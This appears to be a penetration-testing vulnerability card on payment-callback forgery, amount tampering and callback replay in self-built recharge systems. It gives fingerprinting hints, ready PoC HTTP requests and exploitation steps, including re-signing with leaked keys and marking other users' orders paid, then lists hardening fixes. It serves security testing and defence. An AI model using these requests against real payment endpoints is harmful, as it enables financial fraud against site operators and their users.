---
title: Payment Callback Forgery and Amount Tampering (Funds)
cve: None (business logic)
severity: critical
cvss: 9.1
product: Self-developed recharge/payout callbacks (common on gambling, money-mule, and card-selling sites)
versions: Any
ports: 80, 443
keywords: notify, callback, forged callback, amount tampering, replay, signature verification, money mule
verified: false
sources: Compiled from public materials (business logic / implementation / configuration flaw class, no CVE; see references at end)
---

## Fingerprinting

- The order placement endpoint returns `payUrl` / `orderNo` / `amount` / `sign`;
- Callback URLs look like `/notify/alipay`, `/pay/callback`, `/api/recharge/notify`, `/api/daifu/notify`;
- Parameters include both `amount`, `money`, `total_fee`, `trade_status`, `state`.

## Prerequisites

- Ability to register an account and place a minimum-amount order (to observe the callback format and order state machine).
- Ability to obtain a callback sample: commonly via leaked API docs (`/doc.html`, `/swagger-ui.html`), leaked logs, or the `notify_url` in frontend source code.

## PoC (three flaws verified separately)

```http
### A. Callback does not verify signature — forge success directly
POST /api/recharge/notify HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

orderNo=<your own order number>&amount=0.01&state=success&sign=whatever

### B. Amount taken from client request — order amount tampered
POST /api/recharge/create HTTP/1.1
Content-Type: application/json

{"amount":10000,"payAmount":0.01,"channel":"alipay"}

### C. State machine replayable — same callback credited repeatedly
(Replay request A as-is 3 times, observe whether the balance accumulates)
```

## Exploitation Steps

1. Place a minimum-amount order → capture the order request and callback, determine the signature algorithm (`md5(key+amount)`? `RSA`? or none at all).
2. Try A/B/C in sequence; fix the success criteria in advance: **order state change + balance change**, both must hold simultaneously.
3. If a signature exists but the key is leaked (`.env`, frontend JS, callback logs), recompute the signature locally.
4. Deeper: `orderNo` is enumerable → forge "paid" status for other users' orders (business disruption; state the impact scope clearly in the report, don't spam).
5. Record: order number, amount, raw request/response, before/after balance comparison; in the report, state the "maximum financial impact" estimated as per-order amount × replay count.

## Fixes and Mitigations (Hardening)

- Trust only the server-side order table for amounts; the `amount` in the callback is for verification only; reject on mismatch.
- Enforce signature verification (RSA2 / merchant key), plus IP allowlisting for callback sources (Alipay/WeChat/bank egress ranges).
- Idempotency: unique index on `orderNo` + state machine (pending→paid allowed only once); duplicate callbacks return success but do not credit.
- Reconciliation job: compare against channel transaction records daily; alert on discrepancies.

## References

- OWASP Top 10 A04 (Insecure Design); Alipay/WeChat Pay callback signature verification documentation.
